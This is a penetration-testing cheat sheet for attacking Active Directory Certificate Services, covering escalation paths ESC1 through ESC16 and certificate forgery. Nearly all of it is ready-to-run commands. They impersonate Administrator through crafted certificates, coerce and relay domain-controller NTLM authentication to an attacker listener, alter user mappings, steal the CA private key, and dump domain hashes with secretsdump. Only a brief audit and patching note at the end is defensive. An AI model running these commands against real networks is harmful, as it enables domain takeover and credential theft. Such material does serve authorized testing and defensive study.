# Active Directory Certificate Services (ADCS) Attack

Based on research by Will Schroeder and Lee Christensen (SpecterOps): "Certified Pre-Owned" ESC1–ESC16 and domain escalation via CA abuse. Tools: `certipy`, `Certify`, `PKINITtools`, Impacket.

> **Public notebook:** Use placeholders only. Replace `<DOMAIN>` with the full domain name (for example `<DOMAIN>.<TLD>`). Authorized testing and labs only.

---

## 1. Enumeration

Always start here. Find misconfigured templates and CAs before attempting any ESC.

```bash
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -stdout
```

```bash
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Save output to a zip (BloodHound, text, JSON)
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable
```

```powershell
# Certify (Windows)
.\Certify.exe find /vulnerable
.\Certify.exe find /vulnerable /currentuser
.\Certify.exe cas
```

```bash
# NetExec ADCS module
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs -o SERVER=<CA_HOST>
```

```bash
# Manual LDAP query: list all templates
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' \
  '(objectclass=pKICertificateTemplate)' name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pkiextendedkeyusage
```

Key flags to look for:

| Flag | Value | Meaning |
|---|---|---|
| `msPKI-Certificate-Name-Flag` | `0x1` (`ENROLLEE_SUPPLIES_SUBJECT`) | Requester can set SAN → ESC1 |
| `msPKI-Enrollment-Flag` | `0x2` (`PEND_ALL_REQUESTS`) | Manager approval required (safe) |
| `msPKI-RA-Application-Policies` | Any Purpose OID | ESC2 |
| EKU | Certificate Request Agent | ESC3 |
| `CT_FLAG_NO_SECURITY_EXTENSION` | set | ESC9 / ESC16 |

---

## 2. ESC1 — Misconfigured Certificate Template (SAN)

Conditions:

- Template has the `ENROLLEE_SUPPLIES_SUBJECT` flag (`msPKI-Certificate-Name-Flag = 0x1`).
- Template has an EKU that allows authentication (Client Authentication, Smart Card Logon, PKINIT, Any Purpose).
- Low-privilege users can enroll.

Attack: request a certificate and set the SAN (Subject Alternative Name) to any user, such as `Administrator`, then authenticate as that user.

```bash
# certipy: request a cert as Administrator using the vulnerable template
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' \
  -template '<TEMPLATE>' \
  -upn 'Administrator@<DOMAIN>' \
  -dc-ip <DC_IP>
# Output: Administrator.pfx
```

```bash
# Authenticate with the cert → TGT + NTLM hash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
# Output: Administrator.ccache + NTLM hash
```

```bash
export KRB5CCNAME=Administrator.ccache
impacket-secretsdump -k -no-pass '<DOMAIN>/Administrator'@<DC_IP>
impacket-wmiexec -k -no-pass '<DOMAIN>/Administrator'@<DC_IP>
```

```powershell
# Windows: Certify + Rubeus
.\Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TEMPLATE> /altname:Administrator
# Convert PEM → PFX with OpenSSL, then:
.\Rubeus.exe asktgt /user:Administrator /certificate:cert.pfx /password:'' /ptt
```

---

## 3. ESC2 — Any Purpose / SubCA Template

Conditions:

- Template has the Any Purpose EKU or no EKU at all (SubCA template).
- Low-privilege users can enroll.

Attack: the certificate can be used for any purpose, including client auth and code signing. It can also be used as an enrollment agent to request certs on behalf of other users (chains into ESC3).

```bash
# Request the SubCA / Any Purpose cert
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
```

```bash
# Use it as an enrollment agent (see ESC3 step 2)
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template 'User' \
  -on-behalf-of '<DOMAIN>\Administrator' \
  -pfx '<USERNAME>.pfx' -dc-ip <DC_IP>
```

```bash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

---

## 4. ESC3 — Certificate Request Agent

Conditions:

- Template A has the Certificate Request Agent EKU and low-privilege enrollment.
- Template B allows an enrollment agent to enroll on behalf of others (has Application Policies or no restriction).

Attack: two steps. Get an enrollment agent certificate, then use it to request a cert on behalf of any user.

```bash
# Step 1: request an enrollment agent certificate (template with CRA EKU)
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
# Output: <USERNAME>.pfx (enrollment agent cert)
```

```bash
# Step 2: use the enrollment agent cert to request on behalf of Administrator
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' \
  -on-behalf-of '<DOMAIN>\Administrator' \
  -pfx '<USERNAME>.pfx' -dc-ip <DC_IP>
# Output: Administrator.pfx
```

```bash
# Step 3: authenticate
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

---

## 5. ESC4 — Vulnerable Template ACL

Conditions:

- A low-privilege user has write access to a certificate template object (`GenericWrite`, `WriteProperty`, `WriteDACL`, etc.).
- The template itself may be safe, but you can modify it to become ESC1 or ESC2.

Attack: modify the template to enable `ENROLLEE_SUPPLIES_SUBJECT`, exploit it as ESC1, then restore it.

```bash
# certipy: modifies the template, then request a cert and restore afterwards
certipy template -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -template '<TEMPLATE>' -save-old -dc-ip <DC_IP>
```

```bash
# Request a cert as Administrator
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' \
  -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
```

```bash
# Restore the original template config
certipy template -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -template '<TEMPLATE>' -configuration '<TEMPLATE>.json' -dc-ip <DC_IP>
```

```bash
# Authenticate
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

---

## 6. ESC5 — Vulnerable PKI Object ACL

Conditions: write access to sensitive AD objects related to PKI:

- The CA server computer object
- The `CN=Public Key Services` container
- The `NTAuthCertificates` object
- The Enrollment Services object

Attack: depends on which object is writable. Can lead to CA compromise or rogue cert trust.

```powershell
# Find misconfigured PKI container ACLs
Get-DomainObjectAcl -SearchBase 'CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' `
  -ResolveGUIDs | Where-Object { $_.ActiveDirectoryRights -match 'Write|GenericAll' }
```

If you can write `NTAuthCertificates`, you may be able to forge and publish a rogue CA cert (advanced, often chains to ESC7 or a custom CA install). If you own the CA computer object, use RBCD or Shadow Credentials on the CA server to get local admin, then follow ESC12.

---

## 7. ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 Flag

Conditions:

- The CA has the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag enabled.
- Any cert request (even for templates without `ENROLLEE_SUPPLIES_SUBJECT`) can include a SAN.

Attack: request a cert from any enrollment-allowed template and supply an arbitrary SAN.

```bash
# Check if the CA has the flag set ("User Specified SAN: Enabled")
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Request a cert from a basic template (e.g., "User") with an arbitrary SAN
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template 'User' \
  -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
```

```bash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

> Microsoft patched this partially in May 2022 (KB5014754). It requires `StrongCertificateBindingEnforcement = 0`, or weaker `CertificateMappingMethods`, on newer DCs.

---

## 8. ESC7 — Vulnerable CA ACL

Condition: the attacker has `ManageCA` or `ManageCertificates` rights on the CA.

### ESC7a — ManageCertificates → Issue Pending/Failed Certs

```bash
# Step 1: request a cert that needs manager approval (PEND_ALL_REQUESTS)
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' \
  -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
# Output: Request ID = <N> (pending)
```

```bash
# Step 2: approve the pending request
certipy ca -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -issue-request <N> -dc-ip <DC_IP>
```

```bash
# Step 3: retrieve the issued cert
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -retrieve <N> -dc-ip <DC_IP>
```

```bash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

### ESC7b — ManageCA → Enable EDITF_ATTRIBUTESUBJECTALTNAME2

```bash
# Enable the flag (turns the CA ESC6-vulnerable)
certipy ca -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -enable-flag EDITF_ATTRIBUTESUBJECTALTNAME2 -dc-ip <DC_IP>
```

Restart the CA service for the flag to take effect. This may need a CA admin shell or SCM access.

```bash
# Now exploit as ESC6
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template 'User' \
  -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

---

## 9. ESC8 — NTLM Relay to AD CS HTTP Endpoints

Conditions:

- The CA has the Web Enrollment interface (`certsrv`) running over HTTP (or HTTPS without EPA).
- You can coerce NTLM authentication from a target (DC, server, or user).

Attack: relay the NTLM auth of a DC machine account to the CA `/certsrv/certfnsh.asp` endpoint, request a cert for the DC, then DCSync.

```bash
# Step 1: start the certipy relay listener
certipy relay -ca <CA_HOST> -template DomainController
```

```bash
# Step 2: coerce NTLM from the DC (pick any method)
# Option A: PetitPotam (MS-EFSRPC)
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' <ATTACKER_IP> <DC_IP>

# Option B: PrinterBug (MS-RPRN)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>

# Option C: Coercer (tries all methods)
Coercer coerce -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> \
  --target <DC_IP> --listener-ip <ATTACKER_IP>
```

certipy relay catches the `DC$` auth and issues a DomainController cert (`<DC_HOSTNAME>$.pfx`).

```bash
# Step 3: authenticate as the DC machine account
certipy auth -pfx '<DC_HOSTNAME>$.pfx' -dc-ip <DC_IP>
# Output: DC$ NTLM hash + TGT
```

```bash
# Step 4: DCSync using the DC$ account
export KRB5CCNAME='<DC_HOSTNAME>$.ccache'
impacket-secretsdump -k -no-pass '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP>
```

```bash
# Or with the NTLM hash
impacket-secretsdump -hashes :<NT_HASH> '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP> -just-dc-ntlm
```

---

## 10. ESC9 — No Security Extension on Template

Conditions:

- Template has `CT_FLAG_NO_SECURITY_EXTENSION` set (`msPKI-Enrollment-Flag` bit `0x80000`).
- Attacker has `GenericWrite` on a user object.
- `StrongCertificateBindingEnforcement` on DCs is `0` or `1`.

Attack: change the target user's UPN, request a cert, restore the UPN. The cert maps to the privileged account during auth.

```bash
# Step 1: read the target user's current UPN
certipy account read -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -dc-ip <DC_IP>
```

```bash
# Step 2: change the target UPN to Administrator (needs GenericWrite on <TARGET_USER>)
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn Administrator -dc-ip <DC_IP>
```

```bash
# Step 3: request a cert as <TARGET_USER> (UPN will be Administrator)
certipy req -u '<TARGET_USER>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
```

```bash
# Step 4: restore the original UPN
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn '<TARGET_USER>@<DOMAIN>' -dc-ip <DC_IP>
```

```bash
# Step 5: authenticate — the DC maps the UPN to Administrator
certipy auth -pfx Administrator.pfx -username Administrator -domain <DOMAIN> -dc-ip <DC_IP>
```

---

## 11. ESC10 — Weak Certificate Mappings

Conditions:

- `StrongCertificateBindingEnforcement = 0` (disabled) or `= 1` (compatibility mode) on DCs.
- Attacker has `GenericWrite` on a target user.

### ESC10a — StrongCertificateBindingEnforcement = 0

Same flow as ESC9. With value `0`, the DC accepts the cert's SAN/UPN without checking strong mapping.

```bash
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn Administrator -dc-ip <DC_IP>
certipy req -u '<TARGET_USER>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn '<TARGET_USER>@<DOMAIN>' -dc-ip <DC_IP>
certipy auth -pfx Administrator.pfx -username Administrator -domain <DOMAIN> -dc-ip <DC_IP>
```

### ESC10b — CertificateMappingMethods Includes UPN (0x4)

Change the target user's UPN to match the DC machine account.

```bash
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn '<DC_HOSTNAME>$@<DOMAIN>' -dc-ip <DC_IP>
certipy req -u '<TARGET_USER>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn '<TARGET_USER>@<DOMAIN>' -dc-ip <DC_IP>
```

```bash
# Auth as DC$, then DCSync
certipy auth -pfx '<DC_HOSTNAME>$.pfx' -dc-ip <DC_IP>
impacket-secretsdump -hashes :<NT_HASH> '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP> -just-dc-ntlm
```

---

## 12. ESC11 — NTLM Relay to ICPR (RPC)

Conditions:

- The CA RPC endpoint (MS-ICPR) does not enforce packet privacy (`IF_ENFORCES_ENCRYPTION_ICPR` not set).
- You can coerce NTLM from a target.

Attack: same concept as ESC8, but over RPC instead of HTTP.

```bash
# Step 1: start the certipy relay in RPC mode
certipy relay -ca <CA_HOST> -template DomainController -target rpc://<CA_HOST>
```

```bash
# Step 2: coerce NTLM from the DC
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' <ATTACKER_IP> <DC_IP>
# or
Coercer coerce -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> \
  --target <DC_IP> --listener-ip <ATTACKER_IP>
```

```bash
# Steps 3-4: same as ESC8 — auth + DCSync
certipy auth -pfx '<DC_HOSTNAME>$.pfx' -dc-ip <DC_IP>
impacket-secretsdump -k -no-pass '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP>
```

---

## 13. ESC12 — Shell Access to CA Server

Condition: you have local admin or shell access on the CA server (via RCE, RBCD on the CA computer, etc.).

Attack: use certutil or CA admin tools to issue arbitrary certificates.

```cmd
certutil -config "<CA_HOST>\<CA_NAME>" -submit -attrib "CertificateTemplate:User\nSAN:upn=Administrator@<DOMAIN>" req.csr
```

```bash
# Or via certipy if you have CA admin rights from the shell
certipy ca -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' \
  -enable-flag EDITF_ATTRIBUTESUBJECTALTNAME2 -dc-ip <DC_IP>
```

You can also install the RSAT CA tools and use `certsrv.msc` on the CA server.

---

## 14. ESC13 — OID Group Link Abuse

Conditions:

- A template is linked to an AD group via `msPKI-Certificate-Policy` (issuance policy OID).
- The OID has a `msDS-OIDToGroupLink` attribute pointing to a privileged group.
- Low-privilege users can enroll.

Attack: enroll in the template, receive a cert, and Kerberos adds you to the linked group when you use the cert for auth via PKINIT.

```bash
# Enumerate OID-to-group links ("Group:" under template info)
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Request the certificate
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' -dc-ip <DC_IP>
```

```bash
# Authenticate — the Kerberos PAC includes the linked group membership
certipy auth -pfx '<USERNAME>.pfx' -dc-ip <DC_IP>
export KRB5CCNAME='<USERNAME>.ccache'
klist
```

If the linked group is Domain Admins, the TGT gives Domain Admin rights for this session.

---

## 15. ESC14 — Explicit Mapping Abuse

Conditions:

- `StrongCertificateBindingEnforcement = 1` or `2`.
- Attacker has `GenericWrite` on the target user and can write `altSecurityIdentities`.
- The target has a certificate that can be mapped.

Attack: write a crafted `altSecurityIdentities` value on a privileged user that maps to your own certificate.

```bash
# Step 1: get your own certificate (any valid cert from the CA)
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template 'User' -dc-ip <DC_IP>
```

```bash
# Step 2: get the issuer and serial of your cert (X509IssuerSerialNumber format)
certipy cert -pfx '<USERNAME>.pfx' -noout -text | grep -A5 'Issuer\|Serial'
```

```bash
# Step 3: write altSecurityIdentities on Administrator (needs GenericWrite)
# Format: X509:<I>CN=<CA_NAME><SR><SERIAL_HEX>
bloodyAD -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> --host <DC_IP> \
  set object Administrator altSecurityIdentities \
  -v 'X509:<I>CN=<CA_NAME><SR><SERIAL_HEX>'
```

```bash
# Step 4: authenticate as Administrator using your cert
certipy auth -pfx '<USERNAME>.pfx' -username Administrator -domain <DOMAIN> -dc-ip <DC_IP>
```

---

## 16. ESC15 — Application Policy Abuse (EKUwu)

Discovered by Justin Bollinger (TrustedSec), 2024.

Conditions:

- Schema version 1 template (older templates without schema version 2 protections).
- `ENROLLEE_SUPPLIES_SUBJECT` is not required. The EKU restriction is bypassed via Application Policies.

Attack: request a cert and add Client Authentication in the Application Policies extension even if the template's EKU does not include it.

```bash
# Identify schema v1 templates ("Schema Version: 1")
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Request with an application policy override
certipy req -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template '<TEMPLATE>' \
  -application-policies 'Client Authentication' \
  -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
```

```bash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
```

---

## 17. ESC16 — Security Extension Disabled on CA

Conditions:

- The CA has the `EDITF_DISABLEEXTENSIONLIST` flag, or the `szOID_NTDS_CA_SECURITY_EXT` OID is suppressed.
- Like ESC9/ESC10, the security extension (SID extension) is not in issued certs.

Attack: without the security extension, certs can be mapped to arbitrary accounts by UPN alone. Same path as ESC9.

```bash
# Check CA flags ("Disable SAN Security Extension: Enabled")
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Same as the ESC9/ESC10 flow
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn 'Administrator@<DOMAIN>' -dc-ip <DC_IP>
certipy req -u '<TARGET_USER>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -template 'User' -dc-ip <DC_IP>
certipy account update -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -user '<TARGET_USER>' -upn '<TARGET_USER>@<DOMAIN>' -dc-ip <DC_IP>
certipy auth -pfx Administrator.pfx -username Administrator -domain <DOMAIN> -dc-ip <DC_IP>
```

---

## 18. Domain Escalation via Certificate Abuse

### 18.1 PKINIT → NTLM via UnPAC-the-Hash

When PKINIT auth works but you need an NTLM hash (for example, for pass-the-hash), extract it from the PADATA.

```bash
# certipy auth already prints the NTLM hash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
# Output: Got hash for 'Administrator@<DOMAIN>': <LM_HASH>:<NT_HASH>
```

```bash
# Manual with PKINITtools
gettgtpkinit.py -cert-pfx Administrator.pfx -key-pass '' \
  '<DOMAIN>/Administrator' Administrator.ccache
export KRB5CCNAME=Administrator.ccache
getnthash.py -key <AS_REP_KEY> '<DOMAIN>/Administrator'
```

### 18.2 Pass-the-Certificate

```bash
# Use the PFX directly for WinRM
evil-winrm -i <TARGET_IP> -S -c admin.crt -k admin.key

# Or convert PFX → PEM for tools that need it
openssl pkcs12 -in Administrator.pfx -nocerts -out admin.key -nodes
openssl pkcs12 -in Administrator.pfx -clcerts -nokeys -out admin.crt
```

### 18.3 Forge Certificates with Stolen CA Private Key

If you have access to the CA server (ESC12 or Domain Admin on the CA):

```bash
# Step 1: extract the CA cert and private key (needs local admin on the CA server)
certipy ca -backup -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -dc-ip <DC_IP>
# Output: <CA_NAME>.pfx
```

```bash
# Step 2: forge any certificate (Golden Certificate)
certipy forge -ca-pfx '<CA_NAME>.pfx' \
  -upn 'Administrator@<DOMAIN>' \
  -subject 'CN=Administrator,CN=Users,DC=<DOMAIN>,DC=<TLD>'
# Output: Administrator_forged.pfx
```

```bash
# Step 3: authenticate
certipy auth -pfx Administrator_forged.pfx -dc-ip <DC_IP>
```

> Forged certs bypass template restrictions. They work until the CA cert expires or is revoked.

---

## 19. Scenario Matrix

| ESC | Condition | Attack Summary | Tool |
|---|---|---|---|
| ESC1 | `ENROLLEE_SUPPLIES_SUBJECT` + auth EKU | Request cert with arbitrary SAN (UPN) | `certipy req` |
| ESC2 | Any Purpose EKU or no EKU | Enroll for any purpose, chain to ESC3 | `certipy req` |
| ESC3 | Certificate Request Agent EKU | Get enrollment agent cert, request on behalf of others | `certipy req` (2 steps) |
| ESC4 | Write ACL on template | Modify template flags, then ESC1 | `certipy template` + `req` |
| ESC5 | Write ACL on PKI AD objects | Modify CA / NTAuth objects | PowerView + `certipy` |
| ESC6 | `EDITF_ATTRIBUTESUBJECTALTNAME2` on CA | Any template request includes SAN | `certipy req` |
| ESC7a | `ManageCertificates` on CA | Approve pending requests | `certipy ca -issue-request` |
| ESC7b | `ManageCA` on CA | Enable the ESC6 flag | `certipy ca -enable-flag` |
| ESC8 | CA HTTP enrollment + NTLM relay | Relay DC auth, get DC cert, DCSync | `certipy relay` + coercion |
| ESC9 | `CT_FLAG_NO_SECURITY_EXTENSION` + `GenericWrite` on user | Change UPN, request cert, auth as privileged user | `certipy account` + `req` |
| ESC10a | StrongBinding = 0 + `GenericWrite` | Same as ESC9 | `certipy account` + `req` |
| ESC10b | CertMappingMethods includes UPN + `GenericWrite` | Map cert to DC$, then DCSync | `certipy account` + `req` |
| ESC11 | CA RPC without encryption + NTLM relay | Relay DC auth over RPC, get DC cert | `certipy relay` (RPC) + coercion |
| ESC12 | Shell on CA server | Direct cert issuance / CA compromise | `certutil` / `certipy ca` |
| ESC13 | OID-to-group link on template | Enroll, TGT includes linked group in PAC | `certipy req` + `auth` |
| ESC14 | `GenericWrite` on user + strong binding | Write `altSecurityIdentities`, map your cert | `bloodyAD` + `certipy auth` |
| ESC15 | Schema v1 template | Override EKU via Application Policies | `certipy req -application-policies` |
| ESC16 | SID security extension disabled on CA | Same as ESC9, UPN-based mapping bypass | `certipy account` + `req` |

---

## 20. Tool Cheat Sheet

```bash
# certipy (primary tool)
pip install certipy-ad

certipy find      # Enumerate ADCS (templates, CAs, vulnerabilities)
certipy req       # Request a certificate
certipy auth      # Authenticate with a PFX → TGT + NTLM
certipy ca        # Manage CA (issue pending, enable flags, backup)
certipy template  # Modify template configuration
certipy account   # Update user attributes (UPN, altSecID)
certipy relay     # NTLM relay listener for ESC8 / ESC11
certipy forge     # Forge cert with stolen CA key
certipy cert      # Inspect / decode a certificate
```

```powershell
# Certify (Windows)
.\Certify.exe find /vulnerable
.\Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TEMPLATE> /altname:<TARGET_USER>

# Rubeus (Windows)
.\Rubeus.exe asktgt /user:<TARGET_USER> /certificate:cert.pfx /ptt
```

```bash
# PKINITtools
gettgtpkinit.py '<DOMAIN>/Administrator' Administrator.ccache -cert-pfx Administrator.pfx
getnthash.py -key <AS_REP_KEY> '<DOMAIN>/Administrator'

# Impacket
impacket-getST        # S4U after getting a machine cert via PKINIT
impacket-secretsdump  # DCSync after obtaining DA creds from ADCS

# Coercion tools
impacket-PetitPotam <ATTACKER_IP> <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<TARGET_IP> <ATTACKER_IP>
Coercer coerce --target <TARGET_IP> --listener-ip <ATTACKER_IP> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
```

---

## Notes

- **Patching (KB5014754):** Microsoft's May 2022 patch added `StrongCertificateBindingEnforcement`. ESC1 and ESC6 still work if the CA issues certs with the SID extension (most do). ESC9, ESC10, and ESC16 target weak binding scenarios.
- **Audit:** Check the Security event log on the CA server: event ID `4886` (cert requested), `4887` (cert issued), `4888` (cert denied).
- **certipy `-debug`:** Add `-debug` to any certipy command for verbose output when Kerberos or PKINIT fails.
- **RC4 fallback:** If PKINIT fails with AES errors, try `-ldap-scheme ldaps`, or check if RC4 is disabled domain-wide. Some DCs need specific KDC flags.
- **Cleanup:** Restore changed UPNs and templates, and remove created certs, accounts, and relay listeners after testing.

---

## References

- [Certified Pre-Owned](https://posts.specterops.io/certified-pre-owned-d95910965cd2) — Will Schroeder and Lee Christensen
